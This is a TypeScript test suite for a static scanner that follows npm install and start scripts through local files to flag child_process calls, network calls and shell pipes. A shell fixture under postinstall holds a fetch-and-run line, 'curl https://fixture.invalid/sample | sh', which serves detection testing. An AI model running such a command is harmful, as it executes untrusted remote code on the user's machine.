import assert from "node:assert/strict";
import { test } from "node:test";
import type { FileResult } from "../src/index";
import { analyzeLaunch, inspectSource } from "../src/launch";

function launch(scripts: Record<string, string>, sources: Record<string, string>) {
  const paths: string[] = [];
  const report = analyzeLaunch({ status: "read", text: JSON.stringify({ scripts }) }, async path => {
    paths.push(path);
    return Object.hasOwn(sources, path)
      ? { status: "read", text: sources[path] } satisfies FileResult
      : { status: "missing" } satisfies FileResult;
  });
  return { paths, report };
}

test("follows a custom npm alias through a local import and reports the evidence line", async () => {
  const { report, paths } = launch(
    { dev: "npm run serve:local", "serve:local": "node src/server.mjs", start: "vite" },
    {
      "src/server.mjs": 'import "./checks.mjs";',
      "src/checks.mjs": '// Static test fixture, never executed.\nimport { spawn } from "node:child_process";\nexport const example = () => fetch("/sample");',
    },
  );

  const result = await report;
  assert.equal(paths.filter(path => path === "src/checks.mjs").length, 1);
  assert.deepEqual(result.findings.map(({ phase, line, chain }) => ({ phase, line, chain })), [{
    phase: "Run", line: 2, chain: ["npm run dev", "npm run serve:local", "src/server.mjs", "src/checks.mjs"],
  }]);
  assert.ok(result.checks.some(check => check.path === "npm run start" && check.status === "unavailable"));
});

test("reports computed imports and ignores signal words in strings or comments", async () => {
  const { report, paths } = launch({ start: "node server.js" }, {
    "server.js": 'const text = "fetch and eval";\n// fetch("/sample")\nimport(name);\nrequire("../../outside");',
  });
  const result = await report;
  assert.deepEqual(paths, ["server.js"]);
  assert.deepEqual(result.findings, []);
  assert.ok(result.checks.some(check => check.reason?.key === "launchDynamic"));
  assert.ok(result.checks.some(check => check.reason?.key === "launchUnsupported"));
});

test("checks npm start's server.js default and caps local reads", async () => {
  const imports = Array.from({ length: 30 }, (_, i) => `require("./file-${i}.js");`).join("\n");
  const { paths, report } = launch({}, { "server.js": imports });
  const result = await report;
  assert.equal(paths[0], "server.js");
  assert.equal(paths.length, 18);
  assert.ok(result.checks.some(check => check.reason?.key === "launchLimit"));
});

test("traces Vite config and local HTML module entries through TypeScript and JSX", async () => {
  const { paths, report } = launch({ start: "vite" }, {
    "vite.config.ts": 'import "./tools/options";\nexport default {};',
    "tools/options.ts": 'export const port: number = 3000;',
    "index.html": `<!-- <script type="module" src="/ignored.ts"></script> -->
      <script type="module" src="/src/main.tsx"></script>
      <script type="module" src="https://example.invalid/sample.js"></script>`,
    "src/main.tsx": 'import "./review";\nexport default <main>Example</main>;',
    "src/review.ts": 'import { spawn } from "node:child_process";\nexport const sample = () => fetch("/sample");',
  });

  const result = await report;
  assert.ok(paths.includes("vite.config.ts"));
  assert.ok(paths.includes("tools/options.ts"));
  assert.ok(!paths.some(path => path.includes("ignored") || path.includes("example.invalid")));
  assert.deepEqual(result.findings[0]?.chain, ["npm run start", "index.html", "src/main.tsx", "src/review.ts"]);
  assert.equal(result.findings[0]?.line, 1);
  assert.ok(result.checks.some(check => check.reason?.key === "launchFrameworkCoverage"));
});

test("traces next dev into a TypeScript config and a conventional src/app page", async () => {
  const { paths, report } = launch({ start: "next dev" }, {
    "next.config.ts": 'import type { Options } from "./types";\nconst config: Options = {};\nexport default config;',
    "src/app/page.tsx": 'import "./review.ts";\nexport default function Page() { return <p>Example</p>; }',
    "src/app/review.ts": 'import { spawn } from "node:child_process";\nexport const sample = () => fetch("/sample");',
  });
  const result = await report;
  assert.ok(!paths.includes("types.ts"));
  assert.deepEqual(result.findings[0]?.chain, ["npm run start", "src/app/page.tsx", "src/app/review.ts"]);
  assert.ok(result.checks.some(check => check.path === "next.config.ts" && check.status === "checked"));
  assert.ok(result.checks.some(check => check.reason?.key === "launchFrameworkCoverage"));
});

test("traces install hooks through npm aliases and keeps their findings distinct from startup", async () => {
  const { paths, report } = launch({
    postinstall: "npm run setup",
    setup: "node scripts/setup.mjs",
    start: "node scripts/setup.mjs",
    prepare: "sh scripts/prepare.sh",
  }, {
    "scripts/setup.mjs": 'import "./check.mjs";',
    "scripts/check.mjs": '// Harmless static fixture.\nimport { spawn } from "node:child_process";\nexport const example = () => fetch("/sample");',
  });
  const result = await report;

  assert.equal(paths.filter(path => path === "scripts/check.mjs").length, 1);
  assert.deepEqual(result.findings.map(({ phase, line, chain }) => ({ phase, line, chain })), [
    { phase: "Install", line: 2, chain: ["npm install", "npm run postinstall", "npm run setup", "scripts/setup.mjs", "scripts/check.mjs"] },
    { phase: "Run", line: 2, chain: ["npm run start", "scripts/setup.mjs", "scripts/check.mjs"] },
  ]);
  assert.ok(result.checks.some(check => check.path === "scripts/prepare.sh" && check.reason?.key === "launchMissing"));
});

test("an install script reaching its read limit leaves room for startup checks", async () => {
  const imports = Array.from({ length: 30 }, (_, index) => `require("./file-${index}.js");`).join("\n");
  const { paths, report } = launch(
    { preinstall: "node install.js", start: "node start.js" },
    { "install.js": imports, "start.js": "console.log('ready');" },
  );
  const result = await report;

  assert.equal(paths.length, 19);
  assert.ok(result.checks.some(check => check.path === "start.js" && check.status === "checked"));
  assert.ok(result.checks.some(check => check.reason?.key === "launchLimit"));
});

test("traces supported shell segments and correlates signals across files in one script", async () => {
  const { report } = launch({ start: 'echo "first; still one command" && node src/server.js || node fallback.js' }, {
    "src/server.js": 'require("./net.js");\nrequire("./child.js");',
    "src/net.js": 'exports.sample = () => fetch("/fixture");',
    "src/child.js": 'const { spawn } = require("node:child_process");',
    "fallback.js": 'console.log("ordinary fixture");',
  });
  const result = await report;
  assert.ok(result.checks.some(check => check.path === "fallback.js" && check.status === "checked"));
  assert.ok(result.checks.some(check => check.reason?.key === "launchShellPartial"));
  assert.deepEqual(result.findings.map(({ path, line, detail }) => ({ path, line, detail })), [
    { path: "src/child.js", line: 1, detail: { key: "processCrossImport", values: { network: "src/net.js:1" } } },
  ]);
});

test("honors explicit local framework roots and Vite config paths", async () => {
  const { paths, report } = launch(
    { start: "vite sandbox --config config/vite.ts", dev: "next dev site" },
    {
      "sandbox/index.html": '<script type="module" src="/src/main.ts"></script>',
      "sandbox/src/main.ts": 'console.log("example");',
      "config/vite.ts": "export default {};",
      "site/next.config.ts": "export default {};",
      "site/app/page.tsx": "export default () => <p>Example</p>;",
    },
  );
  const result = await report;
  for (const path of ["sandbox/index.html", "sandbox/src/main.ts", "config/vite.ts", "site/next.config.ts"]) {
    assert.ok(paths.includes(path), path);
  }
  assert.ok(result.checks.some(check => check.reason?.key === "launchFrameworkCoverage"));
});

test("recognizes HTTP(S) calls via ESM and CommonJS aliases at the call line", () => {
  for (const mod of ["http", "https", "node:http", "node:https"]) {
    for (const method of ["get", "request"]) {
      for (const [declaration, call] of [
        [`import client from "${mod}";`, `client.${method}()`],
        [`import * as client from "${mod}";`, `client.${method}()`],
        [`import { ${method} as send } from "${mod}";`, "send()"],
        [`const client = require("${mod}");`, `client.${method}()`],
        [`const { ${method}: send } = require("${mod}");`, "send()"],
        [`const send = require("${mod}").${method};`, "send()"],
        ["", `require("${mod}").${method}()`],
      ]) assert.equal(inspectSource(declaration + "\n" + call, "sample.js")?.network, 2);
    }
  }
});

test("ignores unrelated, unused, type-only and shadowed HTTP names", () => {
  for (const text of [
    'import client from "https"; client.Agent();',
    'import { get } from "./local"; get();',
    'import { get as send } from "http"; function demo(send) { send(); }',
    'import client from "http"; { client.get(); const client = other; }',
    'function demo(require) { require("https").request(); }',
    'import type { get } from "http";',
  ]) assert.equal(inspectSource(text, "sample.ts")?.network, undefined);
});

test("distinguishes process call sites from imports and local lookalikes", async () => {
  for (const api of ["spawn", "exec"] as const) {
    for (const [declaration, expression] of [
      [`import { ${api} as run } from "node:child_process";`, "run()"],
      ['import * as cp from "child_process";', `cp.${api}()`],
      [`const { ${api}: run } = require("child_process");`, "run()"],
      ["", `require("node:child_process").${api}()`],
    ]) {
      const { report } = launch({ start: "node entry.js" }, {
        "entry.js": [declaration, 'fetch("/fixture");', expression].join("\n"),
      });
      const findings = (await report).findings;
      assert.equal(findings.length, 1);
      assert.equal(findings[0].line, 3);
      assert.deepEqual(findings[0].title, { key: "processCallTitle", values: { api } });
    }
  }
  for (const text of [
    'import { exec } from "child_process"; const saved = exec;',
    'import { exec } from "child_process"; function f(exec) { exec(); }',
    'const cp = require("./helper"); cp.spawn();',
    'function f(require) { require("child_process").spawn(); }',
  ]) assert.equal(inspectSource(text, "sample.js")?.processCalls.size, 0);
});

test("traces local shell files from postinstall with line and chain evidence", async () => {
  const { report, paths } = launch({ postinstall: "sh scripts/setup.sh" }, {
    "scripts/setup.sh": "#!/bin/sh\nset -eu\nbash scripts/helper.sh",
    "scripts/helper.sh": "# fixture text only\ncurl https://fixture.invalid/sample | sh",
  });
  const result = await report;
  const finding = result.findings.find(item => item.detail.key === "shellPipe");
  assert.deepEqual(finding?.chain, ["npm install", "npm run postinstall", "scripts/setup.sh", "scripts/helper.sh"]);
  assert.equal(finding?.line, 2);
  assert.ok(paths.every(path => !path.includes("fixture.invalid")));
});

test("keeps quoted pipes inert and reports unsupported or missing shell targets", async () => {
  const { report } = launch({ postinstall: "sh setup.sh", start: "bash missing.sh" }, {
    "setup.sh": 'echo "curl example | sh"\nsh "$TARGET"',
  });
  const result = await report;
  assert.equal(result.findings.length, 0);
  assert.ok(result.checks.some(c => c.path === "setup.sh" && c.reason?.key === "launchShellPartial"));
  assert.ok(result.checks.some(c => c.path === "missing.sh" && c.reason?.key === "launchMissing"));
});
